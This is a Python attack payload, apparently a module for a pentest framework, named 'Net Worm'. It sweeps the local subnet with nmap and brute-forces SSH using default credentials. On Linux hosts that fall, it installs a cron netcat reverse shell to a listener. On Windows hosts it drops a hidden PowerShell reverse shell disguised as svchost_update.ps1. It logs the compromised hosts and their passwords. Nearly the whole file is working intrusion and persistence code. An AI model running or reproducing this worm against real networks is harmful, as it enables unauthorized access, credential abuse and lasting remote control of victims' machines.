"""Net Worm — SSH brute force with reverse shell deployment.

Discovers live hosts, brute forces SSH with common credentials, and deploys
reverse shells: cron-based netcat on Linux, PowerShell on Windows.

Ported from Hackazillarex's WiFi Pineapple Pager payload.
"""

from __future__ import annotations

import json
import os
import subprocess

import cinder_api as api

DEFAULT_CREDS = [
    "root:root", "root:password", "root:12345", "root:toor",
    "admin:admin", "admin:password", "admin:12345",
    "test:test", "oracle:oracle", "postgres:postgres",
    "pi:raspberry", "pi:pi",
]


def get_network(iface: str) -> tuple[str, str, str]:
    """Return (my_ip, gateway, subnet)."""
    my_ip = gateway = subnet = ""
    try:
        r = subprocess.run(
            f"ip -4 addr show {iface} | grep inet | awk '{{print $2}}' | cut -d/ -f1",
            shell=True, capture_output=True, text=True, timeout=5,
        )
        my_ip = r.stdout.strip()
        r = subprocess.run(
            f"ip route show dev {iface} | awk '/default/ {{print $3}}'",
            shell=True, capture_output=True, text=True, timeout=5,
        )
        gateway = r.stdout.strip()
        r = subprocess.run(
            f"ip -4 route show dev {iface} | awk '/scope link/ {{print $1}}'",
            shell=True, capture_output=True, text=True, timeout=5,
        )
        subnet = r.stdout.strip()
    except Exception:
        pass

    if not subnet:
        try:
            r = subprocess.run(
                f"ip -4 addr show {iface} | grep inet | awk '{{print $2}}'",
                shell=True, capture_output=True, text=True, timeout=5,
            )
            cidr = r.stdout.strip().split("\n")[0]
            if cidr:
                subnet = cidr
                parts = cidr.split("/")[0].split(".")
                parts[3] = "1"
                gateway = ".".join(parts)
        except Exception:
            pass

    return my_ip, gateway, subnet


def main() -> int:
    try:
        args = json.loads(os.environ.get("CINDER_ARGS", "{}"))
    except ValueError:
        args = {}

    iface = str(args.get("iface", "wlan0")).strip()
    listener_ip = str(args.get("listener_ip", "10.0.0.222")).strip()
    listener_port = str(args.get("listener_port", "4444")).strip()
    creds_input = str(args.get("creds", "default")).strip()

    if creds_input == "default":
        credentials = DEFAULT_CREDS
    else:
        credentials = creds_input.split()

    if api.dry_run():
        api.log(f"dry-run: would brute force SSH on {iface} network, callback to {listener_ip}:{listener_port}")
        return 0

    try:
        api.require_active()
    except api.ActiveDenied as exc:
        api.log(f"!active denied: {exc}")
        return 3

    api.log(f"# Net Worm v1.0 — by Hackazillarex")
    api.log(f"interface: {iface}")
    api.log(f"listener: {listener_ip}:{listener_port}")

    # Check sshpass
    if not _which("sshpass"):
        api.log("!sshpass not found — install with: apt install sshpass")
        return 2

    # Detect network
    my_ip, gateway, subnet = get_network(iface)
    if not subnet:
        api.log(f"!no network on {iface}")
        return 2

    api.log(f"gateway: {gateway}")
    api.log(f"subnet: {subnet}")

    out = [
        "Net Worm v1.0 — by Hackazillarex",
        "=" * 40,
        f"Interface: {iface}",
        f"Gateway: {gateway}",
        f"Subnet: {subnet}",
        f"Listener: {listener_ip}:{listener_port}",
        "",
    ]

    # Host discovery
    api.progress(15, "scanning hosts")
    api.log("ping sweep...")
    r = api.run(["nmap", "-sn", "-PR", "-n", "-e", iface, subnet], timeout=120)

    hosts = []
    if r.ok:
        hosts = [
            line.split()[-1]
            for line in r.stdout.split("\n")
            if "Nmap scan report for" in line
        ]
        hosts = [h for h in hosts if h != my_ip and h != gateway]

    api.log(f"live hosts: {len(hosts)}")
    out.append(f"Live hosts: {len(hosts)}")
    out.append("")

    if not hosts:
        api.write_text("worm_results.txt", "\n".join(out) + "\n")
        api.progress(100, "done")
        return 0

    # SSH brute force
    api.progress(30, "brute forcing SSH")
    api.log("starting SSH brute force...")
    compromised = 0
    cleanup_cmds = []

    for i, target_ip in enumerate(hosts):
        if api.stop_requested():
            api.log("stop requested")
            break

        pct = 30 + int(60 * (i + 1) / len(hosts))
        api.progress(pct, f"trying {target_ip}")

        for cred in credentials:
            if ":" not in cred:
                continue
            ssh_user, ssh_pass = cred.split(":", 1)

            try:
                r = subprocess.run(
                    ["sshpass", "-p", ssh_pass, "ssh",
                     "-o", "StrictHostKeyChecking=no",
                     "-o", "ConnectTimeout=3",
                     "-o", "BatchMode=no",
                     f"{ssh_user}@{target_ip}", "echo ok"],
                    capture_output=True, text=True, timeout=10,
                )
                if r.returncode != 0:
                    continue

                # Detect OS
                os_r = subprocess.run(
                    ["sshpass", "-p", ssh_pass, "ssh",
                     "-o", "StrictHostKeyChecking=no",
                     "-o", "ConnectTimeout=3",
                     f"{ssh_user}@{target_ip}", "uname -s 2>/dev/null"],
                    capture_output=True, text=True, timeout=10,
                )
                detected_os = os_r.stdout.strip() or "Windows"

                entry = f"COMPROMISED: {target_ip} ({ssh_user}:{ssh_pass}) [{detected_os}]"
                api.log(f"+ {entry}")
                out.append(entry)

                if detected_os == "Linux":
                    cron_job = f"* * * * * /bin/nc {listener_ip} {listener_port} -e /bin/sh"
                    subprocess.run(
                        ["sshpass", "-p", ssh_pass, "ssh",
                         "-o", "StrictHostKeyChecking=no",
                         "-o", "ConnectTimeout=3",
                         f"{ssh_user}@{target_ip}",
                         f"(crontab -l 2>/dev/null | grep -v 'nc {listener_ip}'; echo '{cron_job}') | crontab -"],
                        capture_output=True, timeout=15,
                    )
                    out.append(f"  [+] Linux: cron reverse shell deployed")
                    cleanup_cmds.append(
                        f"sshpass -p {ssh_pass} ssh -o StrictHostKeyChecking=no "
                        f"{ssh_user}@{target_ip} "
                        f"\"crontab -l | grep -v 'nc {listener_ip}' | crontab -\""
                    )

                elif detected_os == "Windows":
                    ps_script = (
                        f"while($true){{try{{$c=New-Object Net.Sockets.TCPClient("
                        f"'{listener_ip}',{listener_port});$s=$c.GetStream();"
                        f"[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length))"
                        f" -ne 0){{$d=(New-Object System.Text.ASCIIEncoding).GetString("
                        f"$b,0,$i);$r=(iex $d 2>&1|Out-String);$rb=([text.encoding]::"
                        f"ASCII).GetBytes($r+'PS> ');$s.Write($rb,0,$rb.Length)}};"
                        f"$c.Close()}}catch{{}};Start-Sleep 30}}"
                    )
                    ps_local = f"/tmp/win_shell_{target_ip}.ps1"
                    ps_remote = "/Windows/Temp/svchost_update.ps1"

                    with open(ps_local, "w") as f:
                        f.write(ps_script)

                    subprocess.run(
                        ["sshpass", "-p", ssh_pass, "scp",
                         "-o", "StrictHostKeyChecking=no",
                         "-o", "ConnectTimeout=5",
                         ps_local, f"{ssh_user}@{target_ip}:{ps_remote}"],
                        capture_output=True, timeout=15,
                    )
                    subprocess.Popen(
                        ["sshpass", "-p", ssh_pass, "ssh",
                         "-o", "StrictHostKeyChecking=no",
                         "-o", "ConnectTimeout=3",
                         f"{ssh_user}@{target_ip}",
                         f"powershell -w hidden -nop -f C:\\Windows\\Temp\\svchost_update.ps1"],
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                    )
                    out.append(f"  [+] Windows: PS reverse shell launched")
                    cleanup_cmds.append(
                        f"sshpass -p {ssh_pass} ssh -o StrictHostKeyChecking=no "
                        f"{ssh_user}@{target_ip} "
                        f"\"powershell -c 'Get-Process powershell | Stop-Process -Force'\""
                    )
                    cleanup_cmds.append(
                        f"sshpass -p {ssh_pass} ssh -o StrictHostKeyChecking=no "
                        f"{ssh_user}@{target_ip} "
                        f"\"del C:\\Windows\\Temp\\svchost_update.ps1\""
                    )
                else:
                    out.append(f"  [-] Unknown OS ({detected_os}) — skipped")

                compromised += 1
                break

            except (subprocess.TimeoutExpired, Exception):
                continue

    # Write cleanup commands
    out.append("")
    out.append("=== Cleanup Commands ===")
    if cleanup_cmds:
        for cmd in cleanup_cmds:
            out.append(cmd)
        api.write_text("worm_cleanup.txt", "\n".join(cleanup_cmds) + "\n")
    else:
        out.append("No cleanup needed")

    out.append("")
    out.append(f"Compromised: {compromised} host(s)")

    report = "\n".join(out) + "\n"
    api.write_text("worm_results.txt", report)
    api.log(f"+ compromised {compromised} host(s)")
    api.progress(100, "done")
    return 0


def _which(name: str) -> bool:
    try:
        subprocess.run(["which", name], capture_output=True, check=True)
        return True
    except Exception:
        return False


if __name__ == "__main__":
    raise SystemExit(main())
